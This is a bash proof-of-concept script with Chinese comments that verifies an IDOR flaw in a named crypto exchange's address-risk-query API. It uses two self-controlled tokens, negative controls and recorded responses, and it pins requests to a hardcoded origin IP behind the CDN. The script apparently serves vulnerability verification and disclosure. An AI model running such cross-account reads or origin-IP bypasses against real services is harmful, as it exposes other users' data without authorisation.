#!/bin/bash
# yubit 地址风险查询任务结果 IDOR（水平越权）验证脚本
# 前置：两个自控账号；A 当日额度未耗尽（GET /times）
# 用法：TOK_A=xxx TOK_B=xxx bash yubit_risk_task_idor.sh
set -u
B="${B:-https://www.yubit.com}"
# 目标在 EdgeOne 后：解析到回源 IP 更稳（也可直接用域名）
RESOLVE="${RESOLVE:---resolve www.yubit.com:443:43.174.57.187}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
TOK_A="${TOK_A:?需要账号A的 auth_token}"
TOK_B="${TOK_B:?需要账号B的 auth_token}"
P=/mapi/cht-asset-withdraw/private/address/risk/query
ADDR="${ADDR:-TQn9Y2khEsLJW1ChVWFMSMeRDow5KcbLSE}"   # 任意合法 TRC20 地址

req(){  # req <label> <method> <path> [data] [token]
  local label=$1 method=$2 path=$3 data=${4:-} tok=${5:-}
  echo "=== $label"
  local args=(-sk -m 30 $RESOLVE -H "Connection: close" -H "Accept: application/json"
              -H "platform: pcweb" -A "$UA" -X "$method")
  [ -n "$tok" ] && args+=(-H "Cookie: auth_token=$tok")
  [ -n "$data" ] && args+=(-H "Content-Type: application/json" --data "$data")
  curl "${args[@]}" "$B$path"; echo; sleep 3
}

# 0) 额度基线（A 当日剩余次数，默认 5）
req times_pre GET "$P/times" "" "$TOK_A"

# 1) A 创建风险查询任务 → data 为 32hex requestId
RID=$(curl -sk -m 30 $RESOLVE -H "Connection: close" -H "Accept: application/json" \
      -H "platform: pcweb" -A "$UA" -H "Cookie: auth_token=$TOK_A" \
      -H "Content-Type: application/json" -X POST \
      --data "{\"network\":\"tron\",\"chain_type\":\"TRC20\",\"address\":\"$ADDR\"}" \
      "$B$P/task/create" | sed -n 's/.*"data":"\([0-9a-f]\{32\}\)".*/\1/p')
echo "requestId=$RID"
[ -z "$RID" ] && { echo "create 失败：看是否 35000028(address 校验)/额度耗尽/network-chain_type 配对错"; exit 1; }

# 2) 正控：创建者 A 读回
req task_read_A GET "$P/task/$RID" "" "$TOK_A"

# 3) 越权判定：B（未发起任务）用同一 requestId 读，应返回逐字段相同数据
req task_read_B GET "$P/task/$RID" "" "$TOK_B"

# 4) 阴性对照 1：不登录 → 期望 {"code":26200007,"message":"auth verify fail"}
curl -sk -m 30 $RESOLVE -H "Connection: close" -A "$UA" "$B$P/task/$RID"; echo

# 5) 阴性对照 2：随机 requestId → 期望 {"code":0,"data":null}（说明不可枚举）
req task_read_random GET "$P/task/00000000000000000000000000000000" "" "$TOK_A"

# 6) 额度变化：A 创建成功后 /times 应由 5 变 4（证明结果查询本身不扣额度、扣额度在 create）
req times_after GET "$P/times" "" "$TOK_A"

# 原始报文（参考）
# POST /mapi/cht-asset-withdraw/private/address/risk/query/task/create
#   Cookie: auth_token=<A>
#   {"network":"tron","chain_type":"TRC20","address":"TQn9Y2khEsLJW1ChVWFMSMeRDow5KcbLSE"}
#   -> 200 {"code":0,"message":null,"data":"ee57145936eb4a25a45da3d02fc904f5"}
#
# GET /mapi/cht-asset-withdraw/private/address/risk/query/task/ee57145936eb4a25a45da3d02fc904f5
#   Cookie: auth_token=<A>  -> 200 data{address,network:"tron",currency:"USDT",amount:628521.015561,score:3,risk:null,riskBehavior:null,requestId}
#   Cookie: auth_token=<B>  -> 200 与上图逐字段完全相同（无 403）  ← 越权点
#   无 Cookie               -> {"code":26200007,"message":"auth verify fail"}